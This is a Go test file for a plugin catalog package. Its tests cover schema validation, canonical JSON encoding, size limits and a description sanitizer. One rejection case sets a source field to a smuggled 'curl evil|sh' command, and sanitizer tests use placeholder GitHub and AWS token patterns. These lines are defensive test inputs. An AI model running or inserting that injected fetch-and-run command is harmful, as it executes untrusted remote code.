package catalog

import (
	"bytes"
	"fmt"
	"reflect"
	"slices"
	"strings"
	"testing"
)

func validRow(source string) Plugin {
	return Plugin{
		SchemaVersion: 1, Source: source, RepositoryID: "42", Version: "1.2.3", Tag: "v1.2.3",
		Commit: strings.Repeat("a", 40), CheckedAt: "2025-12-20T03:17:00Z", Description: "Finds facts.",
		Skills: []string{"advocate"}, Rules: []string{}, Scripts: []string{}, Hooks: [][2]string{{"start", "session-start"}},
	}
}

func validCatalog() Catalog {
	return Catalog{SchemaVersion: 1, GeneratedAt: "2025-12-24T03:17:00Z", Plugins: []Plugin{validRow("github:owner/a"), validRow("github:owner/a#beta")}}
}

func TestSnapshotRoundTrip(t *testing.T) {
	original := validCatalog()
	original.Partial = true
	original.Plugins[0].OS = []string{"darwin", "linux"}
	original.Plugins[0].Description = "<b>bold</b> & more"
	original.Plugins[1].Description = ""
	original.Plugins[1].Hooks = [][2]string{{"guard", "pre-tool-use"}, {"start", "session-start"}}

	contents, err := Encode(original)
	if err != nil {
		t.Fatal(err)
	}
	if !bytes.Contains(contents, []byte(`"<b>bold</b> & more"`)) {
		t.Fatalf("Encode escaped HTML: %s", contents)
	}
	decoded, err := Decode(bytes.NewReader(contents))
	if err != nil {
		t.Fatal(err)
	}
	if !reflect.DeepEqual(decoded, original) {
		t.Fatalf("round trip changed the catalog:\n got %+v\nwant %+v", decoded, original)
	}
}

func TestSnapshotRejectsInvalidCatalogs(t *testing.T) {
	for name, mutate := range map[string]func(*Catalog){
		"unknown schema":       func(value *Catalog) { value.SchemaVersion = 2 },
		"unknown row schema":   func(value *Catalog) { value.Plugins[0].SchemaVersion = 2 },
		"non-UTC time":         func(value *Catalog) { value.GeneratedAt = "2025-12-24T03:17:00+01:00" },
		"zero offset":          func(value *Catalog) { value.GeneratedAt = "2025-12-24T03:17:00+00:00" },
		"fractional seconds":   func(value *Catalog) { value.GeneratedAt = "2025-12-24T03:17:00.5Z" },
		"comma fraction":       func(value *Catalog) { value.GeneratedAt = "2025-12-24T03:17:00,5Z" },
		"checked_at without Z": func(value *Catalog) { value.Plugins[0].CheckedAt = "2025-12-20T03:17:00+00:00" },
		"missing plugins":      func(value *Catalog) { value.Plugins = nil },
		"unsorted":             func(value *Catalog) { slices.Reverse(value.Plugins) },
		"duplicate":            func(value *Catalog) { value.Plugins[1] = value.Plugins[0] },
		"command injection":    func(value *Catalog) { value.Plugins[0].Source = "github:owner/a;curl evil|sh" },
		"zero repository id":   func(value *Catalog) { value.Plugins[0].RepositoryID = "042" },
		"20-digit repository":  func(value *Catalog) { value.Plugins[0].RepositoryID = "1" + strings.Repeat("0", 19) },
		"short commit":         func(value *Catalog) { value.Plugins[0].Commit = "abc1234" },
		"tag mismatch":         func(value *Catalog) { value.Plugins[0].Tag = "v9.9.9" },
		"bad version":          func(value *Catalog) { value.Plugins[0].Version, value.Plugins[0].Tag = "1.2", "1.2" },
		"leading-zero prerelease": func(value *Catalog) {
			value.Plugins[0].Version, value.Plugins[0].Tag = "1.2.3-01", "1.2.3-01"
		},
		"future check":       func(value *Catalog) { value.Plugins[0].CheckedAt = "2025-12-25T00:00:00Z" },
		"null skills":        func(value *Catalog) { value.Plugins[0].Skills = nil },
		"unsorted rules":     func(value *Catalog) { value.Plugins[0].Rules = []string{"b", "a"} },
		"bad artifact id":    func(value *Catalog) { value.Plugins[0].Scripts = []string{"Run"} },
		"null hooks":         func(value *Catalog) { value.Plugins[0].Hooks = nil },
		"unknown hook event": func(value *Catalog) { value.Plugins[0].Hooks = [][2]string{{"start", "boot"}} },
		"empty hook event":   func(value *Catalog) { value.Plugins[0].Hooks = [][2]string{{"start", ""}} },
		"unsorted hooks": func(value *Catalog) {
			value.Plugins[0].Hooks = [][2]string{{"start", "stop"}, {"start", "session-start"}}
		},
		"duplicate hooks": func(value *Catalog) {
			value.Plugins[0].Hooks = [][2]string{{"start", "stop"}, {"start", "stop"}}
		},
		"unknown os":          func(value *Catalog) { value.Plugins[0].OS = []string{"plan9"} },
		"empty os":            func(value *Catalog) { value.Plugins[0].OS = []string{} },
		"duplicate os":        func(value *Catalog) { value.Plugins[0].OS = []string{"linux", "linux"} },
		"unsafe description":  func(value *Catalog) { value.Plugins[0].Description = "bell\u0007" },
		"long description":    func(value *Catalog) { value.Plugins[0].Description = strings.Repeat("a", 513) },
		"spaced description":  func(value *Catalog) { value.Plugins[0].Description = "two  spaces" },
		"invalid UTF-8 field": func(value *Catalog) { value.Plugins[0].Description = "Finds\xff facts." },
	} {
		t.Run(name, func(t *testing.T) {
			value := validCatalog()
			mutate(&value)
			if contents, err := Encode(value); err == nil {
				t.Fatalf("Encode accepted %s", contents)
			}
		})
	}
}

func TestSnapshotRejectsNonCanonicalDocuments(t *testing.T) {
	canonical, err := Encode(validCatalog())
	if err != nil {
		t.Fatal(err)
	}
	edit := func(old, replacement string) []byte {
		if !bytes.Contains(canonical, []byte(old)) {
			t.Fatalf("fixture lacks %q", old)
		}
		return bytes.Replace(canonical, []byte(old), []byte(replacement), 1)
	}
	for name, document := range map[string][]byte{
		"case-variant key":      edit(`"source":`, `"SOURCE":`),
		"duplicate key":         edit(`"partial":false`, `"partial":true,"partial":false`),
		"missing partial":       edit(`"partial":false,`, ``),
		"null partial":          edit(`"partial":false`, `"partial":null`),
		"null description":      edit(`"description":"Finds facts."`, `"description":null`),
		"empty description":     edit(`"description":"Finds facts."`, `"description":""`),
		"null os":               edit(`"skills":`, `"os":null,"skills":`),
		"unknown field":         edit(`"partial":false`, `"partial":false,"cursor":"x"`),
		"numeric repository id": edit(`"repository_id":"42"`, `"repository_id":42`),
		"three-element hook":    edit(`["start","session-start"]`, `["start","session-start","x"]`),
		"one-element hook":      edit(`["start","session-start"]`, `["start"]`),
		"escaped character":     edit(`Finds`, `\u0046inds`),
		"invalid UTF-8":         edit(`Finds`, "\xffinds"),
		"leading invalid UTF-8": append([]byte{0xff}, canonical...),
		"indented":              edit(`{"schema_version"`, `{ "schema_version"`),
		"missing newline":       bytes.TrimSuffix(canonical, []byte("\n")),
		"trailing newline":      append(slices.Clone(canonical), '\n'),
		"trailing bracket":      append(slices.Clone(canonical), ']'),
		"trailing data":         append(slices.Clone(canonical), "{}"...),
		"oversized":             append(bytes.Repeat([]byte(" "), MaxBytes), canonical...),
	} {
		t.Run(name, func(t *testing.T) {
			if _, err := Decode(bytes.NewReader(document)); err == nil {
				t.Fatalf("Decode accepted %q", document)
			}
		})
	}
}

func TestEncodeRejectsOversizedCatalog(t *testing.T) {
	value := validCatalog()
	for index := range 40_000 {
		value.Plugins[0].Skills = append(value.Plugins[0].Skills, fmt.Sprintf("skill-%05d", index))
	}
	if contents, err := Encode(value); err == nil {
		t.Fatalf("Encode wrote %d bytes", len(contents))
	}
}

func TestSafeDescription(t *testing.T) {
	for input, want := range map[string]string{
		"  Finds\n\tfacts.  ":                      "Finds facts.",
		"<b>bold</b> & more":                       "<b>bold</b> & more",
		"right\u202eto-left":                       "",
		"invalid \xff byte":                        "",
		"token ghp_" + strings.Repeat("a", 36):     "",
		"key AKIA" + strings.Repeat("Z", 16):       "",
		"see /Users/someone/notes":                 "",
		"home ~/secrets":                           "",
		`windows C:\Users\me`:                      "",
		strings.Repeat("é", MaxDescriptionRunes):   strings.Repeat("é", MaxDescriptionRunes),
		strings.Repeat("é", MaxDescriptionRunes+1): strings.Repeat("é", MaxDescriptionRunes),
	} {
		if got := safeDescription(input); got != want {
			t.Fatalf("safeDescription(%q) = %q, want %q", input, got, want)
		}
	}
}

func TestPackSkipsRowsThatDoNotFit(t *testing.T) {
	oversized := validRow("github:owner/b")
	for index := range 40_000 {
		oversized.Skills = append(oversized.Skills, fmt.Sprintf("skill-%05d", index))
	}
	rows := []Plugin{validRow("github:owner/d"), oversized, validRow("github:owner/a")}

	kept, omitted, err := pack("2025-12-24T03:17:00Z", rows)

	if err != nil || !omitted || !slices.Equal(rowSources(kept), []string{"github:owner/a", "github:owner/d"}) {
		t.Fatalf("pack kept %v omitted=%t err=%v", rowSources(kept), omitted, err)
	}
}

func TestPackFillsExactlyToTheSizeLimit(t *testing.T) {
	for size, fits := range map[int]bool{MaxBytes - 1: true, MaxBytes: true, MaxBytes + 1: false} {
		value := catalogOfSize(t, size)

		kept, omitted, err := pack(value.GeneratedAt, value.Plugins)
		_, encodeErr := Encode(value)

		if err != nil || omitted == fits || (len(kept) == 1) != fits || (encodeErr == nil) != fits {
			t.Fatalf("%d bytes: kept %d omitted=%t err=%v encode=%v, want fits=%t", size, len(kept), omitted, err, encodeErr, fits)
		}
	}
}

// catalogOfSize returns a complete one-row catalog that serializes to
// exactly size bytes.
func catalogOfSize(t *testing.T, size int) Catalog {
	t.Helper()
	value := validCatalog()
	value.Plugins = value.Plugins[:1]
	row := &value.Plugins[0]
	row.Description = "a"
	base, err := marshal(value)
	if err != nil {
		t.Fatal(err)
	}
	for index := range (size - len(base)) / len(`,"skill-00000"`) {
		row.Skills = append(row.Skills, fmt.Sprintf("skill-%05d", index))
	}
	padded, err := marshal(value)
	if err != nil {
		t.Fatal(err)
	}
	row.Description = strings.Repeat("a", 1+size-len(padded))
	if contents, err := marshal(value); err != nil || len(contents) != size {
		t.Fatalf("fixture is %d bytes, want %d: %v", len(contents), size, err)
	}
	return value
}

func TestPackPublishesEmptyCatalog(t *testing.T) {
	kept, omitted, err := pack("2025-12-24T03:17:00Z", nil)
	if err != nil || omitted || kept == nil || len(kept) != 0 {
		t.Fatalf("pack() = %v, %t, %v", kept, omitted, err)
	}
}

func rowSources(plugins []Plugin) []string {
	var names []string
	for _, plugin := range plugins {
		names = append(names, plugin.Source)
	}
	return names
}
